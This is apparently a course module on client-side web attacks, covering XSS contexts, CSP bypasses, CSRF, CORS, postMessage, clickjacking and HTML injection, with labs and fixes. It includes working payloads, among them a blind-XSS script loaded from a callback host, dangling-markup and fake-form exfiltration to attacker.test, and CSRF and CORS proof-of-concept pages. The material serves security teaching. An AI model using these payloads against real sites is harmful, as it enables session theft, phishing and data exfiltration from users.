# Module 6: Client-Side Attacks — XSS, CSRF, CORS, Clickjacking & PostMessage

Client-side vulnerabilities attack **your target's users** directly inside their browsers — leading to session theft, forced actions, account takeovers, internal admin actions, and wormable payloads. Mastering exact **HTML/JS parsing contexts** separates professionals from payload-sprayers.

---

## 6.1 Cross-Site Scripting (XSS) — Context Is Everything

Do not start by pasting `<script>alert(1)</script>`. Start by injecting a **harmless canary** like `bfg7x9"'<>()` and inspecting *exactly where and how* it appears inside the **raw HTTP response** (not just DevTools Elements, which shows post-parsed DOM!).

### Reflected, Stored & DOM-Based XSS at a Glance

Before picking a payload, identify **which type of XSS** you are testing — it changes *how* it triggers and *how severe* the impact is:

| XSS Type | Where It Lives | How It Triggers & Example | Burp Tool |
| :--- | :--- | :--- | :--- |
| **Reflected** | In the current HTTP request, echoed back in one response | Victim clicks a crafted link — e.g. `/search?q=<svg/onload=alert(1)>` | Proxy + **Repeater** |
| **Stored** | Saved in the DB, file, or log; served to everyone | Victim visits the page normally — e.g. comment or admin ticket (**Blind XSS**) | Proxy + **Repeater** / OAST |
| **DOM-Based** | Stays in the browser: JS **Source → Sink** | Victim loads a URL (`?q=` / `#hash`) — e.g. `el.innerHTML = location.hash` | Browser + **DOM Invader** |

> **Severity tip:** Stored XSS hitting every user (or admins) is usually **High/Critical**; Reflected XSS requiring a victim to click a link is typically **Medium/High**; *Self-XSS* (only triggers in your own browser with no way to deliver it to a victim) is normally **out of scope / Informational** unless chained with CSRF or login bugs.

### Context-Aware Breakout Matrix

| Reflection Context | Example Output | Clean Breakout Probe |
| :--- | :--- | :--- |
| **HTML Body** | `<p>USER</p>` | `<img src=x onerror=alert(document.domain)>` or `<svg onload=alert(1)>` |
| **Quoted HTML Attribute** | `<input value="USER">` | `" autofocus onfocus=alert(1) x="` or `"><svg/onload=alert(1)>` |
| **Unquoted HTML Attribute** | `<input value=USER>` | `x onmouseover=alert(1)` |
| **JS Single-Quoted String** | `var q = 'USER';` | `'-alert(1)-'` or `</script><script>alert(1)</script>` |
| **JS Template Literal** | ``var q = `USER`;`` | ``${alert(1)}`` |
| **URL `href` / `src` Attribute** | `<a href="USER">` | `javascript:alert(document.domain)` *(check scheme filtering!)* |
| **JSON Reflected into DOM** | `{"msg":"USER"}` | Check whether client uses `.innerHTML`, `dangerouslySetInnerHTML`, or safe `.textContent` |

> **Why `</script>` works inside a JS string:** The **HTML parser** runs *before* the **JavaScript parser**. Even if the app escapes `'` as `\'`, an unescaped `</script><svg onload=alert(1)>` terminates the `<script>` block right inside the HTML layer!

### DOM-Based XSS & Burp's Built-in **DOM Invader**
DOM XSS never necessarily touches the server — client-side JS reads a **Source** and passes it unsafely into a **Sink**.

- **Common Sources:** `location.search`, `location.hash`, `location.href`, `document.referrer`, `window.name`, `postMessage` (`event.data`), `localStorage`
- **Common Sinks:** `innerHTML`, `outerHTML`, `document.write()`, `eval()`, `setTimeout("...")`, `Function()`, `jQuery.html()`, `$(location.hash)`, `location.href = ...`

**How to use DOM Invader (non-AI, built into Burp's Chromium browser):**
1. Open **Proxy → Intercept → Open browser**.
2. Click the Burp extension icon in the browser toolbar → open **DOM Invader → Settings** → toggle **DOM Invader ON**.
3. Open DevTools (`F12`) → **DOM Invader** tab.
4. Click **Copy canary** and paste it into search fields, URL query params, or `#hash` fragments.
5. DOM Invader immediately highlights every **Source → Sink** hit along with the exact JS stack trace — and offers **Exploit** assistance for `postMessage` and prototype pollution testing!

### Blind XSS (Via Collaborator / OAST)
Inject a callback payload into fields viewed *only by internal admins or support agents* (feedback forms, billing addresses, `User-Agent` logged in admin dashboards, support tickets, PDF invoices):
```html
"><script src="https://YOUR-COLLAB-OR-OAST/x.js"></script>
```
Remember: Blind XSS requires zero immediate reflection. Record *where* you planted each unique marker subdomain (`ticket42.COLLAB`, `ua99.COLLAB`) so you know immediately which endpoint fired!

---

## 6.2 Content Security Policy (CSP) Bypass Techniques

Never give up when you find XSS and hit a `Content-Security-Policy` header. Analyze every directive:

| Weak CSP Directive | Bypass Strategy |
| :--- | :--- |
| `script-src 'unsafe-inline'` | Direct inline scripts/event handlers execute immediately |
| `script-src 'self' https://*.googleapis.com` (or CDN with JSONP) | Call a JSONP endpoint on the allowlisted domain: `<script src="https://allowlisted.cdn/jsonp?callback=alert(1)//">` |
| `script-src 'self' 'unsafe-eval'` + AngularJS/Vue loaded | Use framework sandbox/template expression gadgets (`ng-app`, `{{constructor.constructor('alert(1)')()}}`) |
| Missing `base-uri` with nonce-based CSP | Inject `<base href="https://attacker.test/">` so relative `<script src="/app.js">` loads from attacker's host *with the page's valid nonce!* |
| `script-src` allows file upload path (`'self'`) | Upload a `.js` file (or valid GIF/JS polyglot!) to the app's own domain and load `<script src="/uploads/polyglot.gif">` |
| **Dangling Markup Injection** (strict CSP blocks JS completely) | Inject `<img src='https://attacker.test/log?` (unclosed quote!) to exfiltrate subsequent CSRF tokens from the HTML source |
| `script-src 'none'` on HTML response, no `frame-ancestors` | Chain into Clickjacking or CSS injection exfiltration (`input[value^="a"] { background: url(...) }`) |

---

## 6.3 Cross-Site Request Forgery (CSRF) & `SameSite` Realities

CSRF *(sometimes casually called "client-side request forgery" because it is triggered from the victim's browser rather than the server)* tricks an authenticated victim's browser into sending an unwanted state-changing request automatically — riding along with their saved session cookies. *(Contrast this with **SSRF** in Module 7, where the **server** is tricked into making the request.)*

### Why `SameSite=Lax` Is NOT Always Enough
- **`SameSite=Lax`** (modern browser default when unspecified) still attaches cookies on **top-level `GET` navigations**! If a server changes state on `GET /api/delete?id=5` (or accepts method-override `? _method=DELETE`), `SameSite=Lax` offers zero protection.
- Chrome also enforces a **2-minute grace window** on cookies set *without* an explicit `SameSite` attribute, allowing cross-site `POST` forms within 2 minutes of login!

### Complete CSRF Bypass Checklist
1. **Remove the CSRF token parameter entirely.** (Shockingly common!)
2. **Submit an empty token value:** `csrf=`
3. **Swap token across accounts:** Replace Victim's token with User A's valid token (checks if token is validated against *any* active session vs the *caller's* session).
4. **Method switch:** Change `POST` → `GET` with parameters in query string.
5. **JSON CSRF:** Change `Content-Type: application/json` to `Content-Type: text/plain` using an HTML `<form enctype="text/plain">` trick:
   ```html
   <form action="https://target.test/api/email" method="POST" enctype="text/plain">
     <input name='{"email":"evil@test.com","pad":"' value='"}'>
   </form>
   ```
   *(Server receives `{"email":"evil@test.com","pad":"="}` — valid JSON if the server skips strict `Content-Type` checking!)*
6. **Referer / Origin header bypasses:**
   - Remove `Referer` completely using `<meta name="referrer" content="no-referrer">`.
   - Subdomain/contains check flaw: host PoC at `https://target.test.attacker.example/poc.html` or `?https://target.test`.
7. **Token tied to separate non-session cookie (Double-Submit):** Chain with CRLF/header injection on a subdomain to plant your own matching `csrfKey` cookie.

In Burp Suite Pro, right-click any request → **Engagement tools → Generate CSRF PoC** to test immediately in an isolated browser.

---

## 6.4 CORS Misconfigurations

CORS becomes a **critical data-theft vulnerability** when an endpoint returns sensitive user data *and* pairs a permissive `Access-Control-Allow-Origin` (ACAO) with `Access-Control-Allow-Credentials: true`.

### 4 Classic Bugs to Test in Repeater
Always add/edit the `Origin` request header:
1. **Arbitrary Reflection:** Send `Origin: https://evil.example` → Response reflects `Access-Control-Allow-Origin: https://evil.example` + `Access-Control-Allow-Credentials: true`.
2. **`null` Origin Trust:** Send `Origin: null` → Exploitable via `<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="...">`!
3. **Weak Regex / Prefix / Suffix Match:**
   - `Origin: https://target.test.evil.example`
   - `Origin: https://eviltarget.test`
   - `Origin: https://targetXtest.com` (unescaped `.` regex!)
4. **Trusted Subdomain + XSS:** If `*.target.test` is trusted and *any* forgotten subdomain has XSS, chain them to steal API keys from `app.target.test`.

Minimal proof-of-concept JavaScript (for authorized lab verification):
```html
<script>
fetch("https://target.test/api/account", { credentials: "include" })
  .then(r => r.text())
  .then(data => console.log("Stolen length:", data.length));
</script>
```

---

## 6.5 Clickjacking, `postMessage` & Client-Side Prototype Pollution

- **Clickjacking:** Check responses for `X-Frame-Options: DENY/SAMEORIGIN` and CSP `frame-ancestors 'none'/'self'`. Remember: only high-impact state-changing pages (change email, authorize OAuth, delete account, transfer funds) warrant a real finding — framing a static marketing page is usually Informational!
- **`postMessage` Flaws:** Search JS bundles for `addEventListener('message'` or `window.onmessage`. Look for:
  - Missing or weak `event.origin` checks (`indexOf('target.com')` instead of exact `=== 'https://target.com'`).
  - Passing `event.data` into `innerHTML`, `eval()`, or `location.href` (DOM XSS!).
  - Sending sensitive tokens via `postMessage(token, '*')` (wildcard target origin leaks secrets to any framing page).
- **Open Redirects:** Low impact standalone — **high/critical when chained** into OAuth token theft, SSRF bypasses, or phishing inside SSO flows. Test `?next=//evil.com`, `///evil.com`, `/\evil.com`, `https:evil.com`, `https://evil.com\@target.com`.
- **Client-Side Prototype Pollution:** Test URL query/hash strings like `?__proto__[test]=123` or `?constructor[prototype][test]=123` with **DOM Invader** enabled, then verify `Object.prototype.test` in DevTools console! Chain with DOM gadgets (like `transport_url` or `src` attributes) to reach XSS.

---

## Practical Labs

### Lab 6.1: Breaking Out of a JavaScript String & Using DOM Invader
- **Environment:** PortSwigger Academy — Reflected XSS into JS string / DOM XSS labs.
- **Steps:**
  1. Inject `bfg7x"'<>` into the search bar and view the **raw HTTP response** in Repeater.
  2. Identify the exact surrounding quotes/tags and test `'-alert(document.domain)-'` or `</script><svg onload=alert(1)>`.
  3. On a DOM XSS lab, open Burp's built-in Chromium browser, enable **DOM Invader**, inject its canary, and trace the exact Source → Sink call stack.

### Lab 6.2: CORS Arbitrary Origin Reflection PoC
- **Steps:**
  1. Capture `GET /accountDetails` (authenticated) in Repeater.
  2. Add header `Origin: https://attacker.example` and click **Send**.
  3. Verify response contains both `Access-Control-Allow-Origin: https://attacker.example` AND `Access-Control-Allow-Credentials: true`.
  4. Test `Origin: null` and prefix/suffix variants (`https://lab.example.attacker.test`).

### Lab 6.3: Chaining `postMessage` Missing Origin Check into DOM XSS
- **Steps:**
  1. Search the target's JS files for `addEventListener("message"` in Burp Proxy.
  2. Confirm whether `e.origin` is validated strictly and where `e.data` flows (e.g., `innerHTML` or `location.href`).
  3. Craft a minimal local HTML page containing an `<iframe>` targeting the lab and calling `iframe.contentWindow.postMessage('<img src=x onerror=alert(document.domain)>', '*')`.

---

## 6.6 Browser Security Internals: Parsing Order, `SameSite` & Modern Mitigations

Understanding **why** browsers execute code or attach cookies is what turns guesswork into surgical web security testing.

### The Browser's Three-Stage Parsing Pipeline
Whenever a server returns `Content-Type: text/html`:
```text
1. HTML Parser     -> Tokenizes tags, attributes, entities (&#x27;), and raw-text blocks (<script>, <style>, <textarea>)
2. URL Parser      -> Resolves href/src attributes, schemes (https:, javascript:, data:)
3. JS / CSS Engine -> Executes script blocks and event handlers after HTML decoding!
```
**Why this explains tricky bypasses:**
- Inside an **HTML attribute** (`<a href="javascript:alert(1)">` or `<img onerror="&#x61;lert(1)">`), the **HTML parser decodes HTML entities BEFORE the JS parser runs!** So encoding `a` as `&#x61;` inside an event handler does *not* stop execution.
- Inside a **`<script>` block**, the HTML parser **does NOT decode HTML entities**, yet it *does* terminate the block immediately on seeing `</script>` anywhere — even inside a quoted JavaScript string literal!
- Inside a **`Content-Type: application/json`** response, modern browsers will *not* parse HTML — **unless** the response is missing `X-Content-Type-Options: nosniff` on legacy sniffing contexts, or client-side JS unsafely inserts the JSON string into `.innerHTML`.

### Deep `SameSite` Cookie Behavior Matrix
| Cookie Setting | Top-Level Link (`GET`) | Cross-Site `<form method="POST">` | Cross-Site `fetch()` / `<img>` |
| :--- | :---: | :---: | :---: |
| `SameSite=Strict` | Not sent | Not sent | Not sent |
| `SameSite=Lax` | **Sent** | Not sent *(except 2-min Chrome default window!)* | Not sent |
| `SameSite=None; Secure` | **Sent** | **Sent** | **Sent** |

**Tester takeaway:** Whenever testing CSRF against a target whose cookies use `SameSite=Lax`, focus on:
1. State-changing `GET` endpoints (including frameworks honoring `?_method=POST` or `?_method=DELETE`).
2. Missing `SameSite` attribute (explicitly check the raw `Set-Cookie` header in Repeater!).
3. **Same-site vs Same-origin distinction:** `SameSite` uses the **registrable domain** (eTLD+1), *not* full origin! So `blog.target.example` and `app.target.example` are **same-site** — meaning XSS on *any* forgotten subdomain sends `SameSite=Strict` cookies straight to `app.target.example`!

---

## 6.7 CSP Analysis Deep Dive (Directive-by-Directive Audit)

Always paste a target's full `Content-Security-Policy` header into your notes (or inspect via `CSP Evaluator`) and audit these specific directives:

| Directive | Weak Pattern | Hardened Standard |
| :--- | :--- | :--- |
| `default-src` | Missing or `*` | `'none'` or `'self'` |
| `script-src` | `'unsafe-inline'`, `'unsafe-eval'`, wildcard `https:`, broad allowlisted CDNs hosting JSONP/Angular | Per-response cryptographic **nonce** (`'nonce-...'`) + `'strict-dynamic'` |
| `base-uri` | **Omitted** (allows `<base href="...">` hijacking of relative scripts even with nonces!) | `'none'` or `'self'` |
| `object-src` | Omitted (falls back to `default-src`) | `'none'` |
| `frame-ancestors` | Omitted (allows Clickjacking) | `'none'` or explicit trusted origins |
| `form-action` | Omitted (allows form hijacking of credentials via HTML injection!) | `'self'` |

### Vulnerable vs Hardened `postMessage` Listener Example

**Vulnerable (missing origin check + unsafe DOM sink):**
```javascript
window.addEventListener('message', (event) => {
  // Flaw 1: accepts messages from ANY origin!
  // Flaw 2: uses innerHTML instead of textContent!
  if (event.data.type === 'banner') {
    document.getElementById('notice').innerHTML = event.data.html;
  }
});
```

**Hardened (exact origin allowlist + safe text rendering):**
```javascript
const TRUSTED_ORIGINS = new Set(['https://app.target.example']);

window.addEventListener('message', (event) => {
  if (!TRUSTED_ORIGINS.has(event.origin)) return;
  if (typeof event.data !== 'object' || event.data === null) return;
  if (event.data.type === 'banner' && typeof event.data.text === 'string') {
    document.getElementById('notice').textContent = event.data.text;
  }
});
```

### Lab 6.4: Full CSP & `SameSite` Audit on a Modern SPA
- **Environment:** OWASP Juice Shop or PortSwigger CSRF / CSP labs.
- **Your Mission:** Audit every cookie flag, CSP directive, and `postMessage` listener and determine whether XSS/CSRF defenses hold together end-to-end.
- **Steps:**
  1. Capture the main HTML document response and login `Set-Cookie` headers in **Repeater**.
  2. Check `Content-Security-Policy` against the directive table in §6.7 (note missing `base-uri`, `object-src`, `form-action`, or `frame-ancestors`).
  3. Search all in-scope `.js` files for `addEventListener("message"` / `postMessage(` and record whether exact `===` origin checks are enforced.
  4. Record whether the app exposes any **same-site** state-changing endpoints callable via `GET`.

---

## 6.8 Teacher's Corner: Finally Untangling XSS, CSRF, CORS & Clickjacking

Almost every new student mixes up **CSRF** and **CORS** during interviews. Let's settle that permanently in 30 seconds:

- **XSS (Cross-Site Scripting):** *"The attacker runs their own JavaScript right inside the victim's tab of the bank's website."* Highest client-side power — they can read everything *and* click anything.
- **CSRF (Cross-Site Request Forgery):** *"The attacker tricks the victim's browser into **sending** an unwanted action (like changing an email address) while logged into the bank."* The attacker **cannot read** the bank's reply — it's like slipping a signed check into the mail slot without seeing the receipt.
- **CORS Misconfiguration:** *"The bank accidentally tells the attacker's webpage: sure, feel free to **read** the response too!"* Now the attacker *can* read private balances and API keys cross-origin!
- **Clickjacking:** *"The attacker puts an invisible glass pane over a tempting button ('Claim Free Sticker!'), so when the victim clicks it, they actually click 'Delete Account' underneath."*

### Your First-Minute Sanity Check When Hunting XSS
When you paste a harmless canary like `bfg7x"'<>()` into a search box, **stop and open the raw HTTP response in Repeater** (do not just peek at DevTools Elements!):
1. If you see `bfg7x&quot;&#x27;&lt;&gt;()` inside HTML body text → properly encoded! Move on quickly.
2. If you see raw `bfg7x"'<>()` inside HTML or JavaScript → *now* check the exact characters wrapping it (quotes? `<script>`? attribute?) and test cleanly.
3. If your canary **isn't** in the raw server HTTP response at all, *don't immediately assume it's safe*! Modern React/Vue/Angular apps often render search terms purely in JavaScript — that's your cue to open **Burp's built-in Chromium browser**, turn on **DOM Invader**, and check for DOM-based XSS!

### Quick Accuracy Check
- **Does `SameSite=Lax` stop every CSRF?** No — it allows cookies on top-level `GET` navigations (so any state change mistakenly wired to `GET` remains vulnerable), and Chrome's default when `SameSite` is *omitted* allows cross-site `POST` requests during the first 2 minutes after a cookie is set (PortSwigger calls this the "Lax + POST" 2-minute window).
- **Is `Access-Control-Allow-Origin: *` alone a critical bug?** No! Browsers **refuse** to attach cookies/credentials when `ACAO` is the literal wildcard `*` — *even if* `Access-Control-Allow-Credentials: true` is present. (CORS credential theft requires reflecting a *specific* origin or `null` alongside `ACAC: true`.)

---

## 6.9 Side-by-Side Code: DOM XSS, CORS & `postMessage`

```js
// 1. DOM XSS (Browser JavaScript)
// VULNERABLE: parses untrusted string as live HTML
banner.innerHTML = 'Showing results for: ' + new URLSearchParams(location.search).get('q');
// FIXED: writes strictly as plain text (cannot create tags or event handlers!)
banner.textContent = 'Showing results for: ' + (new URLSearchParams(location.search).get('q') || '');

// 2. CORS REFLECTION + CREDENTIALS (Express)
// VULNERABLE: blindly trusts every Origin header while allowing cookies!
res.setHeader('Access-Control-Allow-Origin', req.headers.origin);
res.setHeader('Access-Control-Allow-Credentials', 'true');
// FIXED: exact allowlist match only (+ Vary: Origin!)
const ALLOWED = new Set(['https://app.target.test', 'https://admin.target.test']);
if (ALLOWED.has(req.headers.origin)) {
  res.setHeader('Access-Control-Allow-Origin', req.headers.origin);
  res.setHeader('Access-Control-Allow-Credentials', 'true');
  res.setHeader('Vary', 'Origin');
}

// 3. postMessage LISTENER (Browser)
// VULNERABLE: accepts messages from ANY iframe/window on the internet
window.addEventListener('message', (e) => handleAction(e.data));
// FIXED: exact origin match before touching e.data!
window.addEventListener('message', (e) => {
  if (e.origin !== 'https://app.target.test') return;
  handleAction(e.data);
});
```

---

## 6.10 HTML Injection (And How It Differs From XSS)

**HTML Injection** happens when untrusted input is rendered directly as raw HTML tags — without necessarily allowing JavaScript execution (for example, because a strict CSP or sanitizer strips `<script>` and `on*=` event handlers).

### HTML Injection vs XSS
- **XSS:** Lets you run arbitrary **JavaScript** inside the victim's browser (steal tokens, call APIs as the victim, rewrite anything dynamically).
- **HTML Injection:** Lets you inject **markup** (`<h1>`, `<a>`, `<form>`, `<style>`, `<img>`, `<meta>`). You can't run JS directly, yet you can still cause serious real-world harm!

### Real-World Risks (Why Programs Still Pay for It)
1. **Convincing Phishing Inside the Trusted Domain:** Inject a fake login box (`<form action="https://attacker.test/steal">...</form>`) directly inside a trusted page's URL. The browser's padlock and domain look 100% legitimate!
2. **Dangling Markup Exfiltration:** Inject an unclosed tag like `<img src='https://attacker.test/log?` to swallow subsequent HTML (including hidden CSRF tokens or private text) up to the next quote character and send it off-site.
3. **Forced Redirects:** Inject `<meta http-equiv="refresh" content="0;url=https://attacker.test">` to bounce users to a malicious site without JS.
4. **Content Spoofing / Defacement:** Alter displayed prices, bank details, or official announcements on a customer-facing page.
5. **Email & PDF Template Abuse:** Injecting HTML inside invoices, welcome emails, or server-rendered PDFs (note: inside headless PDF renderers, HTML injection can escalate straight into **SSRF** via `<iframe>` or `<img src="http://169.254.169.254/...">`!).

### Safe Testing Probes (No Scary Payloads Needed)
In Burp Repeater, test simple non-executing markup first:
- `<h1>HTMLTEST</h1>` or `<b>HTMLTEST</b>` — check if the text renders **large or bold** in the browser instead of literally showing `<b>`.
- `<a href="https://example.com">test</a>` — confirms link injection.
- Check the **raw HTTP response**: if your `<` and `>` came back unencoded (not `&lt;` / `&gt;`), HTML injection is confirmed!

### How to Fix HTML Injection
- **Context-aware HTML encoding** (`<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`, `'` → `&#39;`, `&` → `&amp;`) before rendering untrusted data.
- In modern frontend frameworks, avoid `innerHTML`, `dangerouslySetInnerHTML`, and `v-html`; render plain text (`textContent` / default JSX `{value}`).
- If users *must* submit rich text, use a strict maintained sanitizer like **DOMPurify** with a minimal tag allowlist — and never build your own regex sanitizer!

---

## Go Do This Before Moving On

Client-side skills click *fast* once you play directly inside a real browser:
1. **Beat all 6 levels of [Google XSS Game](https://xss-game.appspot.com/)** today — it takes ~30–45 minutes and builds sharp context-breaking instincts immediately.
2. **Open Burp's built-in Chromium browser, turn ON DOM Invader**, and complete **2 DOM XSS labs + 1 Prototype Pollution lab** on **[PortSwigger Web Security Academy](https://portswigger.net/web-security/alllabs)**.
3. **Complete 2 CSRF labs and 2 CORS labs**, then inspect `Set-Cookie` and `Access-Control-Allow-Origin` on 3 everyday public websites you visit (read-only inspection — no active probing!) just to see how real companies configure them.
4. **Write down the difference between XSS, CSRF, and CORS in 3 plain sentences** in your notebook without looking back at this chapter. If you can explain it cleanly, you actually own it!


